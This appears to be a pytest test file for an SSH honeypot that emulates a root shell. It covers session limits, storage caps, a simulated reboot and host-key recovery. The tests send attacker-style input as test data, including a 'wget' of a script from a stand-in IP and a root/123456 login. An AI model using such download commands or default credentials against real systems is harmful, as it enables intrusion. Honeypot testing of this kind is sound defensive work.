# NovaShield - Copyright (C) 2026 GamerNova.net and Crypto90
# SPDX-License-Identifier: AGPL-3.0-or-later
"""Sessions of the SSH honeypot: places, times, what is stored of them, and what a restart keeps (ssh_honeypot.py)."""
import asyncio
import contextlib
import json
import re
import socket
import time
from collections import OrderedDict, defaultdict
from datetime import timedelta
from pathlib import Path
from types import SimpleNamespace

import asyncssh
import pytest

from novashield import honeybox, honeypot, honeyshell, honeysys, ssh_honeypot
from novashield.db import session_scope
from novashield.models import HoneypotSession, ThreatEvent, ThreatIP, utcnow

KW = dict(username="root", password="123456", known_hosts=None, client_keys=None, config=None, preferred_auth="password", agent_path=None)


@pytest.fixture()
def pot(monkeypatch):
    """A port for the honeypot, nothing left over from other tests, nothing sent."""
    told = []
    monkeypatch.setattr("novashield.honeypot.notify", lambda *a, **k: told.append(a))
    monkeypatch.setattr("novashield.notify.notify", lambda *a, **k: told.append(a))
    monkeypatch.setattr("novashield.realtime.broadcast_block", lambda ips: None)
    monkeypatch.setattr(ssh_honeypot, "_recent", defaultdict(list))
    monkeypatch.setattr(ssh_honeypot, "_stored", {})
    monkeypatch.setattr(ssh_honeypot, "_grace", {})
    monkeypatch.setattr(ssh_honeypot, "_due", {})
    monkeypatch.setattr(honeyshell, "_visitors", OrderedDict())
    for name in ("_waiting", "_written", "_over", "_hours", "_nets"):
        monkeypatch.setattr(honeypot, name, type(getattr(honeypot, name))())

    def clean():
        with session_scope() as db:
            db.query(HoneypotSession).delete()
            db.query(ThreatEvent).filter(ThreatEvent.kind == "ssh_honeypot").delete()
            db.query(ThreatIP).filter(ThreatIP.ip.in_(("127.0.0.1", "198.51.100.5"))).delete()
    clean()
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    yield SimpleNamespace(port=port, told=told)
    asyncio.run(ssh_honeypot.reconfigure(0))
    clean()


def sessions():
    with session_scope() as db:
        return [SimpleNamespace(ip=r.ip, logged_in=r.logged_in, commands=r.commands, urls=r.urls, attempts=r.attempts, due=r.score_due, ended=r.ended_at, sensor=r.sensor)
                for r in db.query(HoneypotSession).order_by(HoneypotSession.id)]


def hits(ip="127.0.0.1"):
    with session_scope() as db:
        return [(e.sample, e.host_id) for e in db.query(ThreatEvent).filter(ThreatEvent.ip == ip, ThreatEvent.kind == "ssh_honeypot")]


def run(coro):
    async def go():
        try:
            return await asyncio.wait_for(coro(), 60)
        finally:
            await ssh_honeypot.reconfigure(0)
    return asyncio.run(go())


def test_one_source_does_not_take_all_places(pot):
    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=False)
        got = []
        for _ in range(ssh_honeypot.MAX_PER_SOURCE):
            got.append(await asyncssh.connect("127.0.0.1", pot.port, **KW))
        assert ssh_honeypot.status()["active"] == ssh_honeypot.MAX_PER_SOURCE
        with pytest.raises((OSError, asyncssh.Error)):
            await asyncssh.connect("127.0.0.1", pot.port, **KW)
        got[0].close()
        await got[0].wait_closed()
        await asyncio.sleep(0.1)
        async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c:
            assert (await c.run("id -u")).stdout == "0\n"
        for c in got[1:]:
            c.close()
    run(go)


def test_who_is_logged_in_and_does_nothing_is_disconnected(pot, monkeypatch):
    monkeypatch.setattr(ssh_honeypot, "OPEN_SECONDS", 1.2)

    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=False)
        idle, busy = await asyncssh.connect("127.0.0.1", pot.port, **KW), await asyncssh.connect("127.0.0.1", pot.port, **KW)
        p = await busy.create_process(term_type="xterm")
        await asyncio.wait_for(idle.wait_closed(), 5)
        await asyncio.sleep(1.5)
        p.stdin.write("echo still-$((40+2))\n")
        seen = ""
        while "still-42" not in seen:
            seen += await asyncio.wait_for(p.stdout.read(4096), 5)
        monkeypatch.setattr(ssh_honeypot, "SESSION_SECONDS", 1)  # and nobody stays longer than a session may last
        await asyncio.wait_for(busy.wait_closed(), 5)
    run(go)


@pytest.mark.parametrize("ai", [False, True])
def test_nobody_is_logged_in_over_the_invented_reboot(pot, monkeypatch, ai):
    """The invented reboot cuts every connection, whatever runs on it, and until the machine is back up nobody gets a shell:
    no connection sees two boots, or the old one after the time the new one names as its start."""
    def reboot(seconds):
        monkeypatch.setattr(honeysys.Identity, "next_boot", lambda self, now, at=time.time() + seconds + 300: at)

    async def slow(sh, line):
        return "too late", 60.0, False

    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=ai)
        async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c:  # the process of the shell takes a while to start
            assert (await c.run("id -u")).stdout == "0\n"
        reboot(6)
        begin = time.monotonic()
        idle, busy = await asyncssh.connect("127.0.0.1", pot.port, **KW), await asyncssh.connect("127.0.0.1", pot.port, **KW)
        assert (await busy.run("id -u")).stdout == "0\n"
        p = await busy.create_process(term_type="xterm")
        monkeypatch.setattr(honeybox, "run", slow)
        late = asyncio.ensure_future(busy.run("apt update"))
        seen = await asyncio.wait_for(p.stdout.read(), 20)
        assert "root@" in seen and p.exit_status is None  # cut off, not logged out
        for c in (idle, busy):
            await asyncio.wait_for(c.wait_closed(), 5)
        assert 4 < time.monotonic() - begin < 20
        with contextlib.suppress(asyncssh.Error, OSError):
            assert "too late" not in ((await late).stdout or "")

        reboot(-299)  # down, and back in a second
        async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c:
            tried = await c.run("uptime -s")
            assert (tried.exit_status, tried.stdout) == (1, "")
            await asyncio.wait_for(c.wait_closed(), 5)
        await honeypot.settle()
    run(go)
    assert ["uptime -s"] in [s.commands for s in sessions()]  # what was tried is recorded all the same


def test_a_login_is_stored_at_once_and_scored_later_even_after_a_restart(pot, monkeypatch):
    async def before():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=True)
        async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c:
            await honeypot.settle()
            s, = sessions()
            left = (s.due - utcnow()).total_seconds()
            assert s.logged_in and s.ended is None and 800 < left <= 900 and s.attempts == [["root", "123456"]]
            assert (await c.run("id -u")).stdout == "0\n"
        # changing another setting does not forget it - also with sensors only (no port of its own)
        await ssh_honeypot.reconfigure(0, shell=True, ai=True)
        assert len(ssh_honeypot._grace) == 1 and not hits()
        for timer, _ in ssh_honeypot._grace.values():  # NovaShield ends without a chance to do anything
            timer.cancel()
        ssh_honeypot._grace.clear()
    asyncio.run(before())
    monkeypatch.setattr(ssh_honeypot, "_resumed", False)

    async def after():
        await ssh_honeypot.reconfigure(0, shell=True, ai=True)
        assert len(ssh_honeypot._grace) == 1 and not hits()  # the time is not over
        for timer, _ in ssh_honeypot._grace.values():
            timer.cancel()
        ssh_honeypot._grace.clear()
        with session_scope() as db:
            db.query(HoneypotSession).update({"score_due": utcnow() - timedelta(minutes=5), "sensor": None})
        monkeypatch.setattr(ssh_honeypot, "_resumed", False)
        await ssh_honeypot.reconfigure(0, shell=True, ai=True)
        await asyncio.sleep(0.1)
        await honeypot.settle()
        assert len(hits()) == 1 and "root" in hits()[0][0] and sessions()[0].due is None
    asyncio.run(after())


def test_when_novashield_stops_open_sessions_are_stored_and_scored(pot):
    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=True)
        c = await asyncssh.connect("127.0.0.1", pot.port, **KW)
        await c.run("wget http://192.0.2.9/x.sh")
        await ssh_honeypot.reconfigure(0)
        s, = sessions()
        assert s.commands == ["wget http://192.0.2.9/x.sh"] and s.urls == ["http://192.0.2.9/x.sh"] and s.ended and s.due is None and len(hits()) == 1
        await asyncio.wait_for(c.wait_closed(), 5)
        await asyncio.sleep(0.1)
        assert len(sessions()) == 1 and ssh_honeypot.status()["active"] == 0
    asyncio.run(go())


def test_the_text_stored_of_a_session_is_limited(pot):
    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=False)
        async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c:
            for n in range(12):
                await c.run(f"echo {n} " + "\N{PILE OF POO}" * 900)
            await c.run("echo short")
    run(go)
    s, = sessions()
    assert len(json.dumps(s.commands)) + len(json.dumps(s.urls)) + len(json.dumps(s.attempts)) <= ssh_honeypot.STORE_SESSION + 200
    assert s.commands[0].startswith("echo 0 ") and s.commands[-1].endswith("more, not stored)") and "echo short" in s.commands


def test_the_sessions_stored_of_a_source_are_limited(pot, monkeypatch):
    monkeypatch.setattr(ssh_honeypot, "STORE_HOUR", (3, 200_000))

    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=False)
        for n in range(6):
            async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c:
                await c.run(f"echo {n}")
    run(go)
    got = sessions()
    assert [s.commands[0] for s in got] == ["echo 0", "echo 1", "echo 2"] and "not stored" in got[2].commands[-1] and len(got[1].commands) == 1


def test_old_sessions_make_room_and_long_ones_are_shortened(pot, monkeypatch):
    monkeypatch.setattr(ssh_honeypot, "KEEP_TRIED", 4)
    monkeypatch.setattr(ssh_honeypot, "KEEP_SESSIONS", 3)
    with session_scope() as db:
        for n in range(8):
            db.add(HoneypotSession(ip="198.51.100.5", attempts=[["root", str(n)]], logged_in=False))
            db.add(HoneypotSession(ip="198.51.100.5", attempts=[["root", "root"]], logged_in=True, commands=[f"echo {n}"] + ["\N{PILE OF POO}" * 900] * 90, urls=["http://192.0.2.9/" + "a" * 400] * 50))
    steps = sum(1 for _ in ssh_honeypot._shrink())
    assert steps >= 6  # one session per transaction
    got = sessions()
    assert [s.attempts[0][1] for s in got if not s.logged_in] == ["4", "5", "6", "7"]
    kept = [s for s in got if s.logged_in]
    assert [s.commands[0] for s in kept] == ["echo 5", "echo 6", "echo 7"]
    assert all(len(json.dumps(s.commands)) + len(json.dumps(s.urls)) < 1.2 * ssh_honeypot.STORE_SESSION and "not stored" in s.commands[-1] for s in kept)


def test_the_interface_says_how_many_sessions_are_kept():
    root = Path(ssh_honeypot.__file__).parent
    for file in (root / "web/assets/pages/settings.js", root / "web/assets/pages/shield.js", root.parent / "docs/SECURITY.md"):
        text = file.read_text(encoding="utf-8")
        assert f"the newest {ssh_honeypot.KEEP_SESSIONS:,}" in text and f"{ssh_honeypot.KEEP_TRIED:,} without one are kept" in text, file.name


def test_a_damaged_host_key_is_replaced(pot, tmp_path, monkeypatch):
    monkeypatch.setattr(ssh_honeypot, "get_settings", lambda: SimpleNamespace(data_dir=tmp_path))
    monkeypatch.setattr(ssh_honeypot, "_keys", {})
    first = ssh_honeypot._host_keys()[0].export_public_key()
    key = tmp_path / "honeypot" / "ssh_host_ed25519_key"
    assert key.stat().st_mode & 0o777 == 0o600 and not list(key.parent.glob("*.new"))
    monkeypatch.setattr(ssh_honeypot, "_keys", {})
    assert ssh_honeypot._host_keys()[0].export_public_key() == first
    for text in ("", "-----BEGIN OPENSSH PRIVATE KEY-----\nnonsense\n"):
        key.write_text(text)
        monkeypatch.setattr(ssh_honeypot, "_keys", {})

        async def go():
            st = await ssh_honeypot.reconfigure(pot.port, shell=True, ai=False)
            assert st["listening"] and not st["error"]
            async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c:
                assert (await c.run("id -u")).stdout == "0\n"
        run(go)
        assert (key.parent / "ssh_host_ed25519_key.damaged").read_text() == text and key.read_text().startswith("-----BEGIN OPENSSH")


def test_no_host_key_at_all_is_an_error_on_the_page_not_the_end(pot, monkeypatch):
    def fail(sensor=None):
        raise RuntimeError("disk full")
    monkeypatch.setattr(ssh_honeypot, "_host_keys", fail)
    st = asyncio.run(ssh_honeypot.reconfigure(pot.port, shell=True, ai=False))
    assert not st["listening"] and st["error"] == "disk full"

    class W:
        closed = False

        def close(self):
            self.closed = True
    w = W()
    asyncio.run(ssh_honeypot.serve_forwarded(None, w, "198.51.100.5", 2222, 5))
    assert w.closed


def test_unusual_input_over_ssh(pot):
    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=True)
        async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c:
            t = time.monotonic()
            for line, part, status in (('echo "`"', "unexpected EOF", 2), ("kill ²", "arguments must be", 1), ("false", "", 1), ("echo " + "a" * 60 + "! | grep -E '(a+)+$'", "", 1), ("exit 7", "", 7),
                                       ("cat /proc/cpuinfo" + (" | cat" + " -" * 20) * 7, "Killed", 137), ("uname; exit", "Linux", 0)):
                r = await asyncio.wait_for(c.run(line), 20)
                assert part in r.stdout and r.exit_status == status, (line, r.stdout[:200], r.exit_status)
            assert time.monotonic() - t < 15
            p = await c.create_process(term_type="xterm")
            seen = ""
            for line in ('echo "`"', 'pgrep "*"', "echo $((6*7))x"):
                p.stdin.write(line + "\n")
            while "42x" not in seen:
                seen += await asyncio.wait_for(p.stdout.read(4096), 10)
            assert "unexpected EOF" in seen
    run(go)


def test_a_session_through_a_sensor_keeps_its_server(pot):
    async def go():
        await ssh_honeypot.reconfigure(0, shell=True, ai=True)
        s = ssh_honeypot._Session("198.51.100.5", 2222, "SSH-2.0-x")
        s.sensor, s.logged_in, s.attempts = 41, True, [["root", "root"]]
        ssh_honeypot._touch_later(s)
        ssh_honeypot._save(s)
        await honeypot.settle()
        assert sessions()[0].sensor == 41
        got, = honeypot.submit(ssh_honeypot._waiting).result(5)
        assert got[0].sensor == 41 and got[0].ip == "198.51.100.5" and 0 < got[1] <= ssh_honeypot.AI_GRACE_S
    run(go)


async def screen_until(p, text, seen=""):
    while text not in seen:
        got = await asyncio.wait_for(p.stdout.read(4096), 20)
        assert got, seen
        seen += got
    return seen


def test_the_line_editor_of_a_terminal(pot):
    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=False)
        async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c:
            p = await c.create_process(term_type="xterm")
            await screen_until(p, "~# ")
            p.stdin.write("echo o\x08one$((1+1))\recho two\r")  # both at once: each one is answered at its own prompt
            seen = await screen_until(p, "two\r\ntwo\r\n")
            assert seen.startswith("echo o\x1b[1D \x1b[1Done$((1+1))\r\none2\r\n") and seen.endswith(":~# echo two\r\ntwo\r\n")
            p.stdin.write("nonsense\x03")
            assert "nonsense" in await screen_until(p, "^C\r\n")
            p.change_terminal_size(40, 20)
            p.stdin.write("\x1b[A3\r")  # the line before, and one more letter
            seen = await screen_until(p, "two3\r\ntwo3\r\n")
            assert "not found" not in seen
            p.stdin.write("echo last$((40+2))")
            p.stdin.write_eof()
            await screen_until(p, "last42\r\n")
            assert (await p.wait()).exit_status == 0
            assert (await c.run("cat; echo $((6*7))", input="x" * 300_000)).stdout == "42\n"
            p = await c.create_process()  # no terminal: lines as they come, one that is too long is cut
            p.stdin.write("echo " + "y" * 200_000 + "\necho end$((40+2))\n")
            seen = await screen_until(p, "end42")
            assert "not found" not in seen and 4000 < max(map(len, re.findall("y+", seen))) < 4096
    run(go)
    assert sessions()[0].commands[:4] == ["echo one$((1+1))", "echo two", "", "echo two3"]


@pytest.mark.parametrize("window", [1024, 2 ** 31 - 1], ids=["a full window", "a full connection"])
def test_what_a_visitor_does_not_read_is_not_kept(pot, monkeypatch, window):
    monkeypatch.setattr(ssh_honeypot, "UNREAD_SECONDS", 1.5)

    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=True)
        c = await asyncssh.connect("127.0.0.1", pot.port, **KW)
        s, = ssh_honeypot._SESSIONS.values()
        s.conn.get_extra_info("socket").setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8192)
        chan, _ = await c.create_session(asyncssh.SSHClientSession, window=window, max_pktsize=min(window, 32768))
        chan.pause_reading()
        if window > 1024:
            c._transport.pause_reading()
        chan.write("x=" + "\N{PILE OF POO}" * 1000 + "\nx=$x$x$x$x\n" + "echo $x$x$x$x$x$x\n" * 1000)
        most, end = 0, time.monotonic() + 30
        while ssh_honeypot._SESSIONS and time.monotonic() < end:
            transport = s.conn._transport
            if transport is not None:
                most = max(most, transport.get_write_buffer_size() + sum(x.get_write_buffer_size() for x in s.conn._channels.values()))
            await asyncio.sleep(0.01)
        assert not ssh_honeypot._SESSIONS and s.lines < 30 and 60_000 < most < 400_000, (s.lines, most)
        c.abort()
    run(go)


async def longest_pause(until, seconds):
    """How long the event loop was busy in one go."""
    start = last = time.monotonic()
    worst = 0.0
    while time.monotonic() - start < seconds or not until.done():
        await asyncio.sleep(0.01)
        worst, last = max(worst, time.monotonic() - last), time.monotonic()
    return worst


def test_typed_keys_take_a_part_of_the_time(pot):
    """A key that draws a long line again takes time: there are pauses in between, and others have their turn."""
    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=False)
        async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c, asyncssh.connect("127.0.0.1", pot.port, local_addr=("127.0.0.2", 0), **KW) as other:
            for _ in range(3):
                chan, _ = await c.create_session(asyncssh.SSHClientSession, term_type="dumb", term_size=(100000, 24))
                chan.write("a" * 1000 + "\x01\x05" * 8000)
            await asyncio.sleep(0.5)
            answer = asyncio.create_task(other.run("id -u"))
            assert await longest_pause(answer, 4) < 1 and answer.result().stdout == "0\n"
    run(go)


def test_who_sends_a_lot_is_read_more_slowly_than_others(pot):
    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=False)
        async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c, asyncssh.connect("127.0.0.1", pot.port, local_addr=("127.0.0.2", 0), **KW) as other:
            sender, = (s for s in ssh_honeypot._SESSIONS.values() if s.source == "127.0.0.1")
            for _ in range(15000):
                c.send_packet(2, b"\0\0\0\0")  # nothing, but it has to be read
            await asyncio.sleep(0.2)
            while not (ssh_honeypot._due.get("127.0.0.1", 0) > time.monotonic() and not sender.conn._transport.is_reading()):
                await asyncio.sleep(0.001)  # what was sent is read in parts, with a pause after each one
            late, soon = asyncio.create_task(c.run("id -u")), asyncio.create_task(other.run("id -u"))
            assert (await soon).stdout == "0\n" and not late.done()
            assert (await late).stdout == "0\n"  # in its turn
    run(go)


def test_commands_that_wait_for_each_other_are_limited(pot, monkeypatch):
    async def slow(sh, line):
        await asyncio.sleep(0.5)
        return "", 0.0, False
    monkeypatch.setattr(honeybox, "run", slow)

    async def go():
        await ssh_honeypot.reconfigure(pot.port, shell=True, ai=False)
        async with asyncssh.connect("127.0.0.1", pot.port, **KW) as c:
            s, = ssh_honeypot._SESSIONS.values()
            for _ in range(40):
                chan, _ = await c.create_session(asyncssh.SSHClientSession, "id")
                chan.abort()
            assert 1 < s.open <= ssh_honeypot.MAX_OPEN
    run(go)


def test_only_a_new_installation_gets_a_further_host_key(monkeypatch, tmp_path):
    """A new one has three kinds like an Ubuntu server. One from before keeps the two its visitors know - nothing is written, so a full disk is no matter."""
    monkeypatch.setattr(ssh_honeypot, "_keys", {})
    monkeypatch.setattr(ssh_honeypot, "get_settings", lambda: SimpleNamespace(data_dir=tmp_path))

    def keys():
        ssh_honeypot._keys.clear()  # as after a restart
        return [(k.get_algorithm(), k.export_public_key()) for k in ssh_honeypot._host_keys()]

    first = keys()
    assert [alg for alg, _ in first] == ["ssh-ed25519", "ssh-rsa", "ecdsa-sha2-nistp256"] and keys() == first
    path, = tmp_path.rglob("ssh_host_ecdsa_key")
    path.unlink()  # what an installation from before has
    opened = ssh_honeypot.os.open

    def no_space(*a, **k):
        raise OSError(28, "No space left on device")
    monkeypatch.setattr(ssh_honeypot.os, "open", no_space)
    assert keys() == first[:2] and set(ssh_honeypot.identity().host_keys) == {"ed25519", "rsa"}
    monkeypatch.setattr(ssh_honeypot.os, "open", opened)
    assert keys() == first[:2] and not path.exists()
    path.with_name("ssh_host_ed25519_key").write_text("")  # damaged: another machine from now on, with all its keys
    assert [alg for alg, _ in keys()] == ["ssh-ed25519", "ssh-rsa", "ecdsa-sha2-nistp256"] and keys()[0] != first[0]
